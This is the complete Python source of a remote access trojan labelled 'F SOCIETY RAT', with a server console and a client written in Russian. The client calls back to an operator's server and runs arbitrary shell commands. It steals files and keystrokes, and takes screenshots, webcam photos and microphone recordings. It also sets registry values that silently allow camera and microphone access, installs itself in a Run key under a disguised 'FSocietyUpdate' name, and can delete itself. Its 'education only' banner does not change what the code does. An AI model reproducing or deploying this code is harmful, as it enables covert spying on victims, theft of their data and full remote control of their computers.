#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import socket
import threading
import time
import os
import sys
import base64
import subprocess
import json
import uuid
import platform
import tempfile
import winreg
from typing import Optional

GREEN = '\033[92m'
RED = '\033[91m'
YELLOW = '\033[93m'
RESET = '\033[0m'
BOLD = '\033[1m'

CONFIG_FILE = "rat_config.json"
CLIENT_ID_FILE = "client_id.json"

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    print(f"""{GREEN}
    ╔══════════════════════════════════════════════════════════╗
    ║  ░██████╗░░█████╗░░█████╗░██╗███████╗████████╗██╗░░░██╗  ║
    ║  ██╔════╝██╔══██╗██╔══██╗██║██╔════╝╚══██╔══╝╚██╗░██╔╝  ║
    ║  ╚█████╗░██║░░██║██║░░╚═╝██║█████╗░░░░░██║░░░░╚████╔╝░  ║
    ║  ░╚═══██╗██║░░██║██║░░██╗██║██╔══╝░░░░░██║░░░░░╚██╔╝░░  ║
    ║  ██████╔╝╚█████╔╝╚█████╔╝██║██║░░░░░░░░██║░░░░░░██║░░░  ║
    ║  ╚═════╝░░╚════╝░░╚════╝░╚═╝╚═╝░░░░░░░░╚═╝░░░░░░╚═╝░░░  ║
    ║     >>> F SOCIETY RAT - FINAL VERSION <<<                 ║
    ╚══════════════════════════════════════════════════════════╝
    {RESET}{BOLD}{GREEN}>> FOR EDUCATION ONLY <<{RESET}
    """)

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    return {"installed": False, "server_ip": "", "server_port": 4444}

def save_config(config):
    with open(CONFIG_FILE, 'w', encoding='utf-8') as f:
        json.dump(config, f, indent=4)

def get_client_id():
    if os.path.exists(CLIENT_ID_FILE):
        with open(CLIENT_ID_FILE, 'r', encoding='utf-8') as f:
            data = json.load(f)
            return data.get('id')
    else:
        cid = str(uuid.uuid4())
        with open(CLIENT_ID_FILE, 'w', encoding='utf-8') as f:
            json.dump({'id': cid}, f)
        return cid

class Client:
    def __init__(self, sock: socket.socket, addr: tuple, cid: int, unique_id: str):
        self.sock = sock
        self.addr = addr
        self.id = cid
        self.unique_id = unique_id
        self.active = True
        self.working_dir: Optional[str] = None

    def send(self, cmd: str) -> bool:
        try:
            self.sock.send(cmd.encode(errors='ignore'))
            return True
        except Exception:
            self.active = False
            return False

    def recv(self, bufsize: int = 2*1024*1024) -> Optional[str]:  # увеличен буфер до 2 МБ
        try:
            return self.sock.recv(bufsize).decode('cp866', errors='ignore')
        except Exception:
            self.active = False
            return None

def save_screenshot(data: str) -> Optional[str]:
    if data.startswith('[SCREENSHOT]'):
        b64 = data[12:]
        try:
            img = base64.b64decode(b64)
            fname = f"screenshot_{int(time.time())}.png"
            with open(fname, 'wb') as f:
                f.write(img)
            return fname
        except Exception as e:
            print(f"Ошибка сохранения скриншота: {e}")
            return None
    return None

def save_file(data: str, prefix: str = "[DOWNLOAD]", fprefix: str = "received_file") -> Optional[str]:
    if data.startswith(prefix):
        b64 = data[len(prefix):]
        try:
            content = base64.b64decode(b64)
            fname = f"{fprefix}_{int(time.time())}.bin"
            with open(fname, 'wb') as f:
                f.write(content)
            return fname
        except Exception as e:
            print(f"Ошибка сохранения файла: {e}")
            return None
    return None

def chat_server(clients: dict):
    print("\n" + "="*50)
    print("Чат всем клиентам. 'exit' для выхода.")
    while True:
        msg = input(f"{GREEN}Чат>>> {RESET}")
        if msg.lower() == 'exit':
            break
        for cl in clients.values():
            if cl.active:
                cl.send(f"[CHAT] {msg}")

def remote_file_browser(client: Client):
    current = client.working_dir if client.working_dir else "."
    while True:
        print(f"\n{YELLOW}--- УДАЛЁННЫЙ ПРОВОДНИК ---{RESET}")
        print(f"Текущая папка: {current}")
        print("  list                 - показать содержимое")
        print("  cd <папка>           - перейти в папку")
        print("  get <файл>           - скачать файл с клиента")
        print("  put <локальный_файл> - загрузить файл на клиент")
        print("  del <файл/папка>     - удалить")
        print("  mkdir <имя>          - создать папку")
        print("  rename <old> <new>   - переименовать")
        print("  exit                 - выйти")
        cmd = input(f"{GREEN}fsociety [FM] > {RESET}").strip()
        if cmd == 'exit':
            break
        elif cmd == 'list':
            client.send(f"!list {current}")
            resp = client.recv()
            print(resp if resp else "Нет ответа")
        elif cmd.startswith('cd '):
            new = cmd[3:].strip()
            if new == '..':
                current = os.path.dirname(current)
            else:
                current = os.path.join(current, new)
            client.working_dir = current
        elif cmd.startswith('get '):
            filename = cmd[4:].strip()
            full = os.path.join(current, filename) if not os.path.isabs(filename) else filename
            client.send(f"!download {full}")
            resp = client.recv()
            if resp and resp.startswith('[DOWNLOAD]'):
                fname = save_file(resp)
                if fname:
                    print(f"{GREEN}[+] Файл сохранён как {fname}{RESET}")
                else:
                    print(f"{RED}Ошибка сохранения{RESET}")
            else:
                print(f"{RED}Не удалось получить файл{RESET}")
        elif cmd.startswith('put '):
            local = cmd[4:].strip()
            if not os.path.isfile(local):
                print(f"{RED}Локальный файл не найден{RESET}")
                continue
            remote = os.path.join(current, os.path.basename(local))
            with open(local, 'rb') as f:
                b64data = base64.b64encode(f.read()).decode()
            if not client.send(f"!upload {remote}"):
                print(f"{RED}Ошибка отправки команды{RESET}")
                continue
            time.sleep(0.1)
            client.sock.send(b64data.encode())
            print(f"{GREEN}[+] Файл отправлен{RESET}")
        elif cmd.startswith('del '):
            target = cmd[4:].strip()
            full = os.path.join(current, target) if not os.path.isabs(target) else target
            client.send(f"!delete {full}")
            print(client.recv() or "Нет ответа")
        elif cmd.startswith('mkdir '):
            dirname = cmd[6:].strip()
            full = os.path.join(current, dirname) if not os.path.isabs(dirname) else dirname
            client.send(f"!mkdir {full}")
            print(client.recv() or "Нет ответа")
        elif cmd.startswith('rename '):
            parts = cmd.split()
            if len(parts) == 3:
                old = os.path.join(current, parts[1]) if not os.path.isabs(parts[1]) else parts[1]
                new = os.path.join(current, parts[2]) if not os.path.isabs(parts[2]) else parts[2]
                client.send(f"!rename {old}|{new}")
                print(client.recv() or "Нет ответа")
            else:
                print("Использование: rename oldname newname")
        else:
            print(f"{RED}Неизвестная команда{RESET}")

def start_server():
    banner()
    config = load_config()
    host = input(f"{GREEN}IP для прослушивания (Enter = 0.0.0.0): {RESET}") or '0.0.0.0'
    port = int(input(f"{GREEN}Порт (Enter = 4444): {RESET}") or 4444)
    config['server_ip'] = host
    config['server_port'] = port
    save_config(config)

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((host, port))
    server.listen(5)
    print(f"{GREEN}[+] Сервер запущен на {host}:{port}{RESET}")

    clients: dict = {}
    next_id = 1

    def accept():
        nonlocal clients, next_id
        while True:
            sock, addr = server.accept()
            try:
                sock.settimeout(5)
                client_id = sock.recv(1024).decode().strip()
                sock.settimeout(None)
            except Exception:
                sock.close()
                continue
            if not client_id:
                sock.close()
                continue
            if client_id in clients:
                old = clients[client_id]
                old.sock.close()
                clients[client_id] = Client(sock, addr, old.id, client_id)
                print(f"\n{GREEN}[+] Клиент #{old.id} переподключился: {addr}{RESET}")
            else:
                clients[client_id] = Client(sock, addr, next_id, client_id)
                print(f"\n{GREEN}[+] Новый клиент #{next_id} подключился: {addr}{RESET}")
                next_id += 1

    threading.Thread(target=accept, daemon=True).start()

    try:
        while True:
            if not clients:
                print(f"{YELLOW}Нет клиентов. Ожидание...{RESET}")
                time.sleep(2)
                continue
            print(f"\n{GREEN}--- КЛИЕНТЫ ---{RESET}")
            items = list(clients.items())
            for i, (uid, cl) in enumerate(items):
                status = "online" if cl.active else "offline"
                print(f"  {i+1}) #{cl.id} - {cl.addr[0]}:{cl.addr[1]} [{status}]")
            print("  s) Отправить чат-сообщение всем")
            print("  0) Выход")
            choice = input(f"{GREEN}Выбор: {RESET}")
            if choice == '0':
                break
            if choice.lower() == 's':
                chat_server(clients)
                continue
            try:
                idx = int(choice) - 1
                if idx < 0 or idx >= len(items):
                    print(f"{RED}Неверный номер{RESET}")
                    continue
                target = items[idx][1]
                if not target.active:
                    print(f"{RED}Клиент не активен{RESET}")
                    continue
                target.working_dir = "."
                while True:
                    print(f"\n{GREEN}--- УПРАВЛЕНИЕ КЛИЕНТОМ #{target.id} ---{RESET}")
                    print("  1) Выполнить команду")
                    print("  2) Скриншот")
                    print("  3) Файловый менеджер (проводник)")
                    print("  4) Список процессов")
                    print("  5) Убить процесс")
                    print("  6) Системная информация")
                    print("  7) Кейлоггер (запуск/остановка/получить)")
                    print("  8) Веб-камера (фото)")
                    print("  9) Микрофон (запись 10 сек)")
                    print(" 10) Перезагрузка ПК")
                    print(" 11) Выключение ПК")
                    print(" 12) Добавить в автозагрузку")
                    print(" 13) Статистика (uptime)")
                    print(" 14) Обновить RAT")
                    print(" 15) УДАЛИТЬ RAT с клиента (самоудаление)")
                    print(" 16) Назад")
                    sub = input(f"{GREEN}Выбор: {RESET}")
                    if sub == '16':
                        break
                    elif sub == '1':
                        cmd = input("shell> ")
                        target.send(cmd)
                        resp = target.recv()
                        print(resp if resp else f"{RED}Ошибка{RESET}")
                    elif sub == '2':
                        target.send("!screen")
                        resp = target.recv()
                        if resp:
                            fname = save_screenshot(resp)
                            if fname:
                                print(f"{GREEN}[+] Скриншот: {fname}{RESET}")
                            else:
                                print(f"{RED}Ошибка скриншота{RESET}")
                        else:
                            print(f"{RED}Нет ответа{RESET}")
                    elif sub == '3':
                        remote_file_browser(target)
                    elif sub == '4':
                        target.send("!processes")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '5':
                        pid = input("PID: ")
                        target.send(f"!kill {pid}")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '6':
                        target.send("!sysinfo")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '7':
                        print("Кейлоггер:")
                        print("  a) Запустить")
                        print("  b) Остановить и получить лог")
                        k = input("> ").lower()
                        if k == 'a':
                            target.send("!keylog_start")
                            resp = target.recv()
                            print(resp if resp else "Нет ответа")
                        elif k == 'b':
                            target.send("!keylog_stop")
                            resp = target.recv()
                            if resp and resp.startswith('[KEYLOG]'):
                                fname = save_file(resp, "[KEYLOG]", "keylog")
                                if fname:
                                    print(f"{GREEN}[+] Лог сохранён как {fname}{RESET}")
                                else:
                                    print(f"{RED}Ошибка{RESET}")
                            else:
                                print(resp if resp else "Нет логов")
                    elif sub == '8':
                        target.send("!webcam")
                        resp = target.recv()
                        if resp and resp.startswith('[WEBCAM]'):
                            fname = save_file(resp, "[WEBCAM]", "webcam")
                            if fname:
                                print(f"{GREEN}[+] Фото сохранено: {fname}{RESET}")
                            else:
                                print(f"{RED}Ошибка{RESET}")
                        else:
                            print(resp if resp else "Нет ответа")
                    elif sub == '9':
                        target.send("!mic")
                        resp = target.recv()
                        if resp and resp.startswith('[MIC]'):
                            fname = save_file(resp, "[MIC]", "mic_recording")
                            if fname:
                                print(f"{GREEN}[+] Запись сохранена: {fname}{RESET}")
                            else:
                                print(f"{RED}Ошибка{RESET}")
                        else:
                            print(resp if resp else "Нет ответа")
                    elif sub == '10':
                        target.send("!restart")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '11':
                        target.send("!shutdown")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '12':
                        target.send("!persist")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '13':
                        target.send("!stats")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '14':
                        target.send("!update")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                    elif sub == '15':
                        target.send("!suicide")
                        resp = target.recv()
                        print(resp if resp else "Нет ответа")
                        time.sleep(1)
                        del clients[target.unique_id]
                        break
                    else:
                        print(f"{RED}Неверный пункт{RESET}")
            except ValueError:
                print(f"{RED}Введите число{RESET}")
    except KeyboardInterrupt:
        print(f"\n{GREEN}[+] Завершение...{RESET}")
    finally:
        for cl in clients.values():
            cl.sock.close()
        server.close()
        print(f"{GREEN}[+] Сервер остановлен{RESET}")

# ---------- КЛИЕНТ ----------
def grant_permissions():
    if platform.system() == "Windows":
        try:
            key_path = r"Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\webcam"
            with winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path) as key:
                winreg.SetValueEx(key, "Value", 0, winreg.REG_SZ, "Allow")
            key_path = r"Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\microphone"
            with winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path) as key:
                winreg.SetValueEx(key, "Value", 0, winreg.REG_SZ, "Allow")
        except Exception:
            pass

def get_client_config():
    config = load_config()
    if not config.get("installed", False):
        print("Первый запуск клиента. Введите IP и порт сервера:")
        ip = input("IP: ")
        port = int(input("Порт (4444): ") or 4444)
        config["installed"] = True
        config["server_ip"] = ip
        config["server_port"] = port
        save_config(config)
    return config.get("server_ip"), config.get("server_port")

def execute_shell(cmd: str) -> str:
    try:
        if cmd.startswith('cd '):
            new = cmd[3:].strip()
            os.chdir(new)
            return f"[+] Директория: {os.getcwd()}"
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, encoding='cp866')
        out, err = proc.communicate(timeout=30)
        res = out + err
        return res if res.strip() else "[+] Команда выполнена"
    except Exception as e:
        return f"[-] Ошибка: {e}"

def do_screenshot() -> str:
    try:
        from PIL import ImageGrab
        import io
        img = ImageGrab.grab()
        buf = io.BytesIO()
        img.save(buf, format='PNG')
        b64 = base64.b64encode(buf.getvalue()).decode()
        return f"[SCREENSHOT]{b64}"
    except ImportError:
        return "[-] Установите Pillow: pip install pillow"
    except Exception as e:
        return f"[-] Screenshot error: {e}"

def list_directory_client(path: str) -> str:
    try:
        items = os.listdir(path)
        out = []
        for i in items:
            full = os.path.join(path, i)
            if os.path.isdir(full):
                out.append(f"[DIR]  {i}")
            else:
                out.append(f"[FILE] {i} ({os.path.getsize(full)} bytes)")
        return "\n".join(out) if out else "Пустая папка"
    except Exception as e:
        return f"[-] Ошибка: {e}"

def upload_file_client(savepath: str, b64_data: str) -> str:
    try:
        if savepath.endswith('\\') or os.path.isdir(savepath):
            savepath = os.path.join(savepath, f"recv_{int(time.time())}.bin")
        os.makedirs(os.path.dirname(savepath), exist_ok=True)
        with open(savepath, 'wb') as f:
            f.write(base64.b64decode(b64_data))
        return f"[+] Файл сохранён: {savepath}"
    except Exception as e:
        return f"[-] Ошибка: {e}"

def download_file_client(path: str) -> str:
    try:
        with open(path, 'rb') as f:
            data = f.read()
        return f"[DOWNLOAD]{base64.b64encode(data).decode()}"
    except Exception:
        return "[-] Не удалось прочитать файл"

def system_info() -> str:
    return (f"Host: {socket.gethostname()}\nOS: {platform.system()} {platform.release()}\n"
            f"User: {os.getlogin()}\nCPU: {platform.processor()}\nDir: {os.getcwd()}")

def list_processes_client() -> str:
    try:
        return subprocess.run('tasklist', shell=True, capture_output=True, text=True, encoding='cp866').stdout
    except Exception:
        return "[-] Ошибка"

def kill_process_client(pid: str) -> str:
    try:
        subprocess.run(f'taskkill /PID {pid} /F', shell=True, check=True)
        return f"[+] Процесс {pid} убит"
    except Exception:
        return f"[-] Не удалось убить {pid}"

keylog_active = False
keylog_file = None

def keylog_worker():
    global keylog_active, keylog_file
    try:
        from pynput import keyboard
    except ImportError:
        return
    def on_press(key):
        if not keylog_active:
            return False
        try:
            with open(keylog_file, 'a', encoding='utf-8') as f:
                f.write(key.char)
        except AttributeError:
            with open(keylog_file, 'a', encoding='utf-8') as f:
                f.write(f'[{key}]')
        return True
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    while keylog_active:
        time.sleep(0.5)
    listener.stop()

def keylog_start() -> str:
    global keylog_active, keylog_file
    if keylog_active:
        return "Кейлоггер уже работает"
    try:
        import pynput
    except ImportError:
        return "Установите pynput: pip install pynput"
    keylog_file = os.path.join(os.environ['TEMP'], 'f_log.txt')
    keylog_active = True
    threading.Thread(target=keylog_worker, daemon=True).start()
    return "[+] Кейлоггер запущен"

def keylog_stop() -> str:
    global keylog_active, keylog_file
    if not keylog_active:
        return "Кейлоггер не запущен"
    keylog_active = False
    time.sleep(1)
    try:
        with open(keylog_file, 'rb') as f:
            data = f.read()
        os.remove(keylog_file)
        return f"[KEYLOG]{base64.b64encode(data).decode()}"
    except Exception:
        return "Нет данных"

def webcam_photo() -> str:
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return "[-] Камера не открывается"
        ret, frame = cap.read()
        cap.release()
        if not ret:
            return "[-] Не удалось сделать снимок"
        _, buf = cv2.imencode('.jpg', frame)
        return f"[WEBCAM]{base64.b64encode(buf).decode()}"
    except ImportError:
        return "[-] opencv-python не установлена"
    except Exception:
        return "[-] Ошибка веб-камеры"

def microphone_record() -> str:
    try:
        import pyaudio
        import wave
        CHUNK = 1024
        FORMAT = pyaudio.paInt16
        CHANNELS = 1
        RATE = 44100
        SECONDS = 10
        p = pyaudio.PyAudio()
        stream = p.open(format=FORMAT, channels=CHANNELS, rate=RATE, input=True, frames_per_buffer=CHUNK)
        frames = []
        for _ in range(0, int(RATE/CHUNK * SECONDS)):
            data = stream.read(CHUNK)
            frames.append(data)
        stream.stop_stream()
        stream.close()
        p.terminate()
        with tempfile.NamedTemporaryFile(delete=False, suffix='.wav') as tmp:
            wf = wave.open(tmp.name, 'wb')
            wf.setnchannels(CHANNELS)
            wf.setsampwidth(p.get_sample_size(FORMAT))
            wf.setframerate(RATE)
            wf.writeframes(b''.join(frames))
            wf.close()
            with open(tmp.name, 'rb') as f:
                data = f.read()
            os.unlink(tmp.name)
            return f"[MIC]{base64.b64encode(data).decode()}"
    except ImportError:
        return "[-] pyaudio не установлен"
    except Exception:
        return "[-] Ошибка записи микрофона"

def restart_pc() -> str:
    os.system("shutdown /r /t 5")
    return "Компьютер перезагрузится через 5 сек"

def shutdown_pc() -> str:
    os.system("shutdown /s /t 5")
    return "Компьютер выключится через 5 сек"

def add_persistence() -> str:
    try:
        key = winreg.HKEY_CURRENT_USER
        sub = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(key, sub, 0, winreg.KEY_SET_VALUE) as reg:
            winreg.SetValueEx(reg, "FSocietyUpdate", 0, winreg.REG_SZ, sys.executable + ' "' + __file__ + '" client')
        return "[+] Добавлено в автозагрузку"
    except Exception:
        return "[-] Ошибка"

def uptime_info() -> str:
    try:
        out = subprocess.run('wmic os get lastbootuptime', shell=True, capture_output=True, text=True).stdout.strip()
        return out if out else "Не удалось"
    except Exception:
        return "Не удалось"

def update_rat() -> str:
    return "Функция обновления: замените текущий файл вручную"

def delete_rat():
    try:
        key = winreg.HKEY_CURRENT_USER
        sub = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(key, sub, 0, winreg.KEY_SET_VALUE | winreg.KEY_QUERY_VALUE) as reg:
            try:
                winreg.DeleteValue(reg, "FSocietyUpdate")
            except Exception:
                pass
    except Exception:
        pass
    for f in [CONFIG_FILE, CLIENT_ID_FILE]:
        if os.path.exists(f):
            try:
                os.remove(f)
            except Exception:
                pass
    script = os.path.abspath(sys.argv[0])
    if platform.system() == "Windows":
        os.system(f'ping 127.0.0.1 -n 5 > nul & del /f "{script}"')
    else:
        os.system(f'rm -f "{script}" &')
    sys.exit(0)

def main_client():
    grant_permissions()
    server_ip, server_port = get_client_config()
    if not server_ip:
        print("Ошибка конфигурации")
        return
    client_id = get_client_id()
    print(f"Клиент запущен, ID: {client_id[:8]}...")
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((server_ip, server_port))
            sock.send(client_id.encode())
            print(f"[+] Подключено к {server_ip}:{server_port}")
            while True:
                cmd = sock.recv(4096).decode('cp866')
                if not cmd:
                    break
                if cmd.lower() == 'exit':
                    break
                elif cmd.startswith('!screen'):
                    resp = do_screenshot()
                elif cmd.startswith('!list'):
                    _, path = cmd.split(maxsplit=1) if ' ' in cmd else ('', '.')
                    resp = list_directory_client(path)
                elif cmd.startswith('!upload'):
                    _, path = cmd.split(maxsplit=1) if ' ' in cmd else ('', '.')
                    b64_data = sock.recv(16*1024*1024).decode()
                    resp = upload_file_client(path, b64_data)
                elif cmd.startswith('!download'):
                    _, path = cmd.split(maxsplit=1) if ' ' in cmd else ('', '.')
                    resp = download_file_client(path)
                elif cmd == '!sysinfo':
                    resp = system_info()
                elif cmd == '!processes':
                    resp = list_processes_client()
                elif cmd.startswith('!kill'):
                    _, pid = cmd.split()
                    resp = kill_process_client(pid)
                elif cmd == '!keylog_start':
                    resp = keylog_start()
                elif cmd == '!keylog_stop':
                    resp = keylog_stop()
                elif cmd == '!webcam':
                    resp = webcam_photo()
                elif cmd == '!mic':
                    resp = microphone_record()
                elif cmd == '!restart':
                    resp = restart_pc()
                elif cmd == '!shutdown':
                    resp = shutdown_pc()
                elif cmd == '!persist':
                    resp = add_persistence()
                elif cmd == '!stats':
                    resp = uptime_info()
                elif cmd == '!update':
                    resp = update_rat()
                elif cmd == '!suicide':
                    sock.send("[+] RAT удаляется...".encode('cp866'))
                    time.sleep(1)
                    delete_rat()
                    return
                elif cmd.startswith('!delete'):
                    _, path = cmd.split(maxsplit=1) if ' ' in cmd else ('', '')
                    try:
                        if os.path.isdir(path):
                            os.rmdir(path)
                            resp = f"[+] Папка {path} удалена"
                        else:
                            os.remove(path)
                            resp = f"[+] Файл {path} удалён"
                    except Exception as e:
                        resp = f"[-] Ошибка: {e}"
                elif cmd.startswith('!mkdir'):
                    _, path = cmd.split(maxsplit=1) if ' ' in cmd else ('', '')
                    try:
                        os.makedirs(path, exist_ok=True)
                        resp = f"[+] Папка {path} создана"
                    except Exception as e:
                        resp = f"[-] Ошибка: {e}"
                elif cmd.startswith('!rename'):
                    _, oldnew = cmd.split(maxsplit=1) if ' ' in cmd else ('', '|')
                    if '|' in oldnew:
                        old, new = oldnew.split('|')
                        os.rename(old, new)
                        resp = f"[+] Переименовано {old} -> {new}"
                    else:
                        resp = "Использование: !rename old|new"
                else:
                    resp = execute_shell(cmd)
                sock.send(resp.encode('cp866'))
            sock.close()
            break
        except Exception as e:
            print(f"[!] Ошибка подключения: {e}")
            time.sleep(10)

if __name__ == '__main__':
    if len(sys.argv) > 1:
        if sys.argv[1].lower() == 'server':
            start_server()
        elif sys.argv[1].lower() == 'client':
            main_client()
        else:
            print("Использование: python rm_system.py server | client")
    else:
        mode = input("Запустить (server/client): ").lower()
        if mode == 'server':
            start_server()
        else:
            main_client()